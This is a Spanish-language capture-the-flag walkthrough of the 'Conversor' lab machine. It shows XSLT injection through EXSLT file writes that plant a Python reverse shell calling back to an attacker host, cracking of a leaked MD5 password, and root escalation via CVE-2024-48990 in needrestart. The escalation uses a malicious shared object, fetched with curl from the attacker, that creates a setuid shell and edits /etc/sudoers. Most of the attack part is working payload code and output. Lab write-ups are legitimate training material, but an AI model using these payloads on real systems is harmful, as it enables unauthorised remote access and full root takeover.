### 1. Enumeración de puertos

Enumeramos los puertos abiertos del sistema objetivo para identificar posibles vectores de ataque.

```bash
nmap -p22,80 -Pn -sSVC -n --min-rate 5000 10.10.11.92 -oN scan -vvv
```

Salida:

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.52
|_http-title: Did not follow redirect to http://conversor.htb/
|_http-server-header: Apache/2.4.52 (Ubuntu)
Service Info: Host: conversor.htb; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

En el puerto 80 (HTTP) encontramos el dominio `conversor.htb`, que añadimos al archivo `/etc/hosts`.

### 2. Enumeración del puerto 80 / HTTP

Durante la enumeración del servicio **HTTP (puerto 80)** se identificó una aplicación web llamada **Conversor**, cuya funcionalidad principal es convertir archivos **XML + XSLT a HTML**.

Al acceder a la ruta `/about`, la aplicación permite **descargar el código fuente completo** del proyecto, lo cual representa una **fuga de información crítica**.

### 3. Análisis del código fuente

Al revisar el archivo principal (`app.py`) se identifican los siguientes puntos relevantes:

- **Tecnología:** Flask (Python), SQLite y la librería **lxml.etree** para procesar XML y XSLT.
- **Autenticación:** las contraseñas se almacenan usando **MD5**, un algoritmo obsoleto e inseguro, y no existe protección contra fuerza bruta.

#### Punto crítico: función `/convert`

La vulnerabilidad principal se encuentra en la función:

```python
@app.route('/convert', methods=['POST'])
def convert():
```

Aquí la aplicación acepta archivos **XML** y **XSLT** del usuario y los procesa con **lxml.etree.XSLT**, pero **no valida ni filtra el contenido del XSLT**. Aunque el XML tiene algunas protecciones (`resolve_entities=False`, `no_network=True`), el archivo XSLT no tiene ninguna validación.

#### Vulnerabilidad: XSLT Injection

Debido a la falta de validación del XSLT, es posible abusar de funcionalidades peligrosas como `document()`, acceso al sistema de archivos y, dependiendo del entorno, ejecución de comandos. Esta vulnerabilidad está documentada en PayloadsAllTheThings como **XSLT Injection**.

#### Información clave en `install.md`

En el archivo `install.md` se revela un **cron job** que se ejecuta cada minuto como el usuario `www-data`:

```bash
* * * * * www-data for f in /var/www/conversor.htb/scripts/*.py; do python3 "$f"; done
```

### 4. Explotación

#### Paso 1: Preparación del XSLT malicioso

Dado que la aplicación no valida el contenido del XSLT, abusamos de extensiones EXSLT para **escribir archivos arbitrarios en el sistema**. Primero creamos un XML válido:

```xml
<?xml version="1.0"?>
<test>hola</test>
```

El siguiente XSLT utiliza `exploit:document` para escribir un script Python malicioso dentro de `/var/www/conversor.htb/scripts/`, directorio que el cron ejecuta cada minuto como `www-data`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
                xmlns:exploit="http://exslt.org/common"
                extension-element-prefixes="exploit"
                version="1.0">
  <xsl:template match="/">
    <html>
      <body>
        <exploit:document href="/var/www/conversor.htb/scripts/bda.py" method="text">
#!/usr/bin/env python3
import socket, subprocess, os
IP = "IP_DEL_ATACANTE"
PORT = 9001
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((IP, PORT))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
subprocess.call(["/bin/bash", "-i"])
        </exploit:document>
        reverse shell upload success!
      </body>
    </html>
  </xsl:template>
</xsl:stylesheet>
```

#### Paso 2: Obtención de la reverse shell

Una vez enviados el XML y el XSLT a través del conversor, el cron ejecuta automáticamente el script Python. En la máquina atacante levantamos un listener:

```bash
rlwrap nc -lvnp 9001
```

Resultado:

```
Listening on 0.0.0.0 9001
Connection received on 10.10.11.92 42260
www-data@conversor:~$
```

Obtenemos una shell como `www-data`.

### 5. Acceso a credenciales

Desde la shell accedemos a la base de datos SQLite en `/var/www/conversor.htb/instance/users.db` y extraemos el hash del usuario `fismathack`:

```
fismathack:5b5c3ac3a1c897c94caad48e6c71fdec
```

Crackeando el hash MD5 obtenemos la contraseña `Keepmesafeandwarm`.

### 6. Acceso por SSH

Verificamos las credenciales y accedemos por SSH:

```bash
nxc ssh conversor.htb -u fismathack -p Keepmesafeandwarm
```

```
[+] fismathack:Keepmesafeandwarm  Linux - Shell access!
```

Obtenemos la flag de usuario.

### 7. Escalada de privilegios

Ejecutamos `sudo -l`:

```
User fismathack may run the following commands on conversor:
    (ALL : ALL) NOPASSWD: /usr/sbin/needrestart
```

Podemos ejecutar **needrestart como root sin contraseña**. Identificamos la versión:

```bash
sudo /usr/sbin/needrestart -v
# needrestart v3.7
```

**needrestart 3.7** es vulnerable a **CVE-2024-48990**, que permite escalada a root secuestrando el mecanismo de importación de Python mediante `PYTHONPATH` y un objeto compartido malicioso.

#### Payload (objeto compartido)

```c
#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>
#include <unistd.h>
static void a() __attribute__((constructor));
void a() {
    if(geteuid() == 0) {
        setuid(0); setgid(0);
        const char *shell =
            "cp /bin/sh /tmp/poc; chmod u+s /tmp/poc; "
            "grep -qxF 'ALL ALL=(ALL) NOPASSWD: /tmp/poc' /etc/sudoers || "
            "echo 'ALL ALL=(ALL) NOPASSWD: /tmp/poc' >> /etc/sudoers";
        system(shell);
    }
}
```

Compilamos:

```bash
gcc -shared -fPIC -o __init__.so lib.c
```

#### Preparación del exploit en la víctima

```bash
#!/bin/bash
set -e
cd /tmp
mkdir -p malicious/importlib
curl http://<IP_ATACANTE>:8000/__init__.so -o /tmp/malicious/importlib/__init__.so
cat << 'EOF' > /tmp/malicious/e.py
import time, os
while True:
    try:
        import importlib
    except:
        pass
    if os.path.exists("/tmp/poc"):
        print("Got shell!")
        os.system("sudo /tmp/poc -p")
        break
    time.sleep(1)
EOF
cd /tmp/malicious
PYTHONPATH="$PWD" python3 e.py 2>/dev/null
```

#### Ejecución

En la máquina atacante servimos el `.so`:

```bash
python3 -m http.server 8000
```

En la víctima ejecutamos `runner.sh` y, en otra terminal, disparamos needrestart:

```bash
sudo /usr/sbin/needrestart
```

### 8. Obtención de root

```
Got shell!
whoami
root
```

Obtenemos la flag de root, completando la máquina Conversor.
